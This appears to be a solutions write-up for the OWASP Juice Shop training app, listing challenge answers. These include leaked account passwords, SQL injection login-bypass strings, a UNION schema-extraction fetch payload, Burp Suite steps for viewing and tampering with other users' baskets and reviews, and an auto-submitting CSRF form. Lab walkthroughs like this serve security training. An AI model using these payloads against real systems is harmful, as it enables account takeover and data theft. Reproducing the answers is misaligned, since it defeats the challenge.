# Juice shop Solutions

### Identification and Authentication Failures

This category involves vulnerabilities related to weak credentials, session management, or flawed authentication processes that allow unauthorized access.

#### Sensitive Data Exposure (Credential Leak)

- **Target Account:** `mc.safesearch@juice-sh.op`
- **Password:** `Mr. N00dles`

#### Security Misconfiguration (Exposed Backup/KeePass File)

- **Primary Credentials:**
  - **Email:** `support@juice-sh.op`
  - **Password:** `J6aVjTgOpRs@?51!Zkq2AYnCE@RF$P`
- **Fallback Exploitation Method:**
  1. Open your terminal and navigate to the exposed directory: `http://192.168.20.47:8000/ftp`
  2. Download the `incident-support.kbdx` file.
  3. Go to the Web KeePass application at [app.keeweb.info](https://app.keeweb.info/).
  4. Upload the `.kbdx` file and unlock it using the master password: `Support2022!`

### Injection

#### SQL Injection (SQLi) Bypass Login

By injecting `' OR 1=1 --`, the SQL query logic is altered to always evaluate to true, bypassing password verification.

##### 1. Login as Admin

- **Username:** `' OR 1=1 --`
- **Password:** `1ms23cs155` _(or any arbitrary string)_

##### 2. Login as Jim

- **Username:** `jim@juice-sh.op’--`
- **Password:** `1234` _(or any arbitrary string)_

##### 3. Login as Bender

- **Username:** `bender@juice-sh.op’--`
- **Password:** `1234` _(or any arbitrary string)_

#### SQL Injection (UNION-Based Database Schema Extraction)

Extracting the underlying SQLite database schema via the search bar API wrapper.

- **Exploit Method:** Open Browser DevTools (`Inspect` -> `Console`) and execute the following payload:

```Javascript
fetch("/rest/products/search?q=a')) UNION SELECT sql,2,3,4,5,6,7,8,9 FROM sqlite_master--")
```

### Broken Access Control

These flaws allow attackers to bypass authorization checks and perform actions outside of their intended permissions (such as modifying parameters or viewing other users' data).

#### Broken Access Control (Delete 5-Star Feedback)

- **Exploit Steps:**
  1. Authenticate and log in with an **Admin** account.
  2. Navigate directly to the administrative dashboard URL: `http://(IP):(port)/#/administration`
  3. Locate the 5-star comments and delete them from the UI.

#### Broken Access Control (View Basket / Insecure Direct Object Reference)

- **Exploit Steps:**
  1. Configure your browser to route traffic through **Burp Suite**.
  2. Log in to the application.
  3. Capture the basket request, turn **Intercept ON**, and modify the path to point to a different basket ID (e.g., changing `/rest/basket/1` to `/rest/basket/2`).
  4. Forward the modified request to view another user's basket.

#### Broken Access Control / Parameter Tampering (Manipulating Basket)

- **Exploit Steps:**
  1. Ensure **Burp Suite** intercept is active.
  2. Add an item to your basket.
  3. In the captured `POST` request, duplicate or manipulate the payload parameter structure (e.g., adding a second Basket ID block or altering values) to force unauthorized item additions.
  4. Forward the request.

#### Broken Access Control (Sensitive Data / Improper Directory Listing)

- **Exploit Steps:**
  1. Force navigate your browser straight to the exposed FTP directory by changing the URL to: `http://(IP):(port)/#/ftp`

### Security Misconfiguration

#### Cross-Site Request Forgery (CSRF)

Forcing an authenticated user to perform an unwanted action (updating their username) via an external HTML form payload.

- **Exploit Payload:**

```html
<form action="http://(IP):(port)/profile" method="PUT">
  <input name="username" value="CSRF" />
  <input type="submit" />
</form>
<script>
  document.forms[0].submit();
</script>
```

#### Broken Access Control / Spoofing (Forged Review)

- **Exploit Steps:**
  1. Ensure **Burp Suite** is properly configured and intercepting traffic.
  2. Log in with your active account.
  3. Navigate to a product page and click **Submit review**.
  4. With **Intercept ON**, catch the request and change the `email` parameter value to: `mc.safesearch@juice-sh.op`
  5. Forward the request to post a review on behalf of another user.

#### Broken Access Control / Spoofing (Forged Feedback)

- **Exploit Steps:**
  1. Route traffic through **Burp Suite**.
  2. Navigate to the **Customer Feedback** section in the side bar menu.
  3. Type out your feedback, turn **Intercept ON**, and click submit.
  4. In the intercepted parameters, alter the `user_id` value to `1` (or another target victim's ID).
  5. Forward the request.
